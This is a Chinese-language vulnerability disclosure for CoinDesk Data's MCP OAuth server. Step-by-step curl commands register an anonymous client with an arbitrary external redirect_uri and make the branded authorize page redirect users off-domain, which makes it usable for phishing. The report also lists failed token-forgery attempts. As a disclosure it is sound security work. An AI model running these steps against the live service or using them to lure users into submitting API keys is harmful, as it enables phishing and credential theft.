# CoinDesk Data MCP（mcp.coindesk.com）匿名 DCR + 任意外域 redirect_uri 外跳

## 结论
- **阳性**：完全匿名的动态客户端注册 + 任意 https 外域 redirect_uri 被接受；授权页提交后（即使 API Key 无效）302 到外域，真实浏览器主帧离开 coindesk.com。可作品牌域 OAuth 钓鱼 / 开放重定向。
- **阴性边界**：无有效 API Key 时拿不到 code/token；/mcp 仅收 HS256 且密钥不可推导；/token 无 client_credentials；无 keyless 生产 key 回退；www.coindesk.com 制品零引用该主机（不能归因 www 注入面）。

## 前置条件
- mcp.coindesk.com:443 可达（Cloudflare 前置）。
- 无需任何账号 / Cookie / Authorization，只需一个验证者可控的 https 回调地址。
- 无需有效 CoinDesk Data API Key（错误分支即触发外域 302）。
- 本机有代理时 curl 必须 `--noproxy '*'`；授权页需要保持同一会话的 csrf_token Cookie。

## 复现步骤

### 1) 匿名 DCR（RFC 7591）
```bash
curl -sS --noproxy '*' -i -X POST 'https://mcp.coindesk.com/register' \
  -H 'Content-Type: application/json' \
  -d '{"redirect_uris":["https://httpbin.org/anything/qa23564cb"],
       "token_endpoint_auth_method":"none",
       "grant_types":["authorization_code"],
       "response_types":["code"]}'
```
期望：`HTTP/2 201` + JSON `{"client_id":"...","client_secret":"...","redirect_uris":["https://httpbin.org/anything/qa23564cb"],"token_endpoint_auth_method":"client_secret_basic"}`
- 带随机 Bearer 同样 201（鉴权头被忽略）。
- 负控：`{}` → 400 redirect_uris required；`javascript:` / `data:` / 协议相对 `//evil.example` → 400 must be absolute https URIs。

### 2) 打开真实授权页（先拿 csrf Cookie）
```bash
curl -sS --noproxy '*' -c cj.txt -i -G 'https://mcp.coindesk.com/authorize' \
  --data-urlencode 'response_type=code' \
  --data-urlencode 'client_id=<上一步 client_id>' \
  --data-urlencode 'redirect_uri=https://httpbin.org/anything/qa23564cb' \
  --data-urlencode 'state=qa23564e2e2' \
  --data-urlencode 'scope=openid' \
  --data-urlencode 'code_challenge=<S256挑战>' \
  --data-urlencode 'code_challenge_method=S256'
```
期望：`200`，`<title>CoinDesk Data - API Setup</title>`，`Set-Cookie: csrf_token=...; Path=/authorize; Max-Age=600; HttpOnly; Secure; SameSite=Strict`，表单 `id="setup-form" method="POST" action="/authorize"` 的隐藏字段回填 client_id / redirect_uri / state（外域被原样回显）。

### 3) 提交表单 → 外域 302
```bash
curl -sS --noproxy '*' -b cj.txt -i -X POST 'https://mcp.coindesk.com/authorize' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'client_id=<同上>' \
  --data-urlencode 'redirect_uri=https://httpbin.org/anything/qa23564cb' \
  --data-urlencode 'state=qa23564s3' \
  --data-urlencode 'csrf_token=<页面/cookie 值>' \
  --data-urlencode 'api_key=qa23564-invalid-key' \
  --data-urlencode 'code_challenge=<S256挑战>' \
  --data-urlencode 'code_challenge_method=S256'
```
期望：`HTTP/2 302`，`location: https://httpbin.org/anything/qa23564cb?error=access_denied&error_description=invalid+API+key&state=qa23564s3`

### 4) 真实浏览器端到端（最终判据）
Chromium（Chrome UA）打开步骤 2 的 URL → 在 api_key 输入框填任意值 → 提交 setup-form：
```
GET  mcp.coindesk.com/authorize  200
POST mcp.coindesk.com/authorize  302
GET  httpbin.org/anything/...    200
final_origin = https://httpbin.org
Referer: https://mcp.coindesk.com/
```
判据：主帧确实离开 coindesk.com 落到验证者域；页面不显示 client 身份，用户只看到 CoinDesk 品牌页。

## 对照/负控（失败时的常见原因）
| 动作 | 结果 |
|---|---|
| POST /authorize 缺 csrf_token | 403 invalid CSRF token |
| GET/POST 使用未注册的 redirect_uri | 400 invalid client_id or redirect_uri |
| 随机 client_id | 400 |
| 不带 code_challenge | 302 到已注册 uri，error=missing+code_challenge（当前强制 PKCE） |
| /token Basic <client_id:client_secret> + 假 code | 400 invalid_grant |
| /token 错误 secret 或无认证 | 401 invalid_client（WWW-Authenticate: Basic realm="CoinDesk-MCP"） |

说明：uri 与 client 签名绑定（client_id 是带 uri 的签名结构），所以**必须**先 /register 再 /authorize，不能直接把任意未注册外域塞进去。

## 利用上限 / 阴性边界（2026-11-18 复核）
- /token 不支持 client_credentials（unsupported_grant_type）；无有效 Data API Key 无法获得 code/token。
- /mcp 仅接受 HS256；alg none / RS256 / 36 组自造 HS256（client_secret、cid、id 等作 key）全 401；jwks 404 → 无法伪造 MCP 令牌。
- GET/PUT/DELETE /register/<cid> 404；静态路径穿越 400/404；无 keyless / demo / null 等生产 key 回退。
- www.coindesk.com 抓 10 类页面 + 168 个 /_next chunk（约 4MB），mcp.coindesk.com / /authorize / client_id 命中 0 → 该主机与 www 注入面无关。

## 影响面
- 影响仅限 mcp.coindesk.com 子域：品牌域可信链接 → 诱导用户提交 API Key → 浏览器（及错误/授权结果）送往任意外域。
- **未实测**：持有有效 CoinDesk Data API Key 时 302 是否携带授权码（按 OAuth 语义应为 code）；已实测的是错误分支即可把主帧带出 coindesk.com。
- 证伪条件：/register 需鉴权、/authorize 不放行已注册外域 uri、或真实浏览器主帧不离开 coindesk.com —— 实测均未出现。
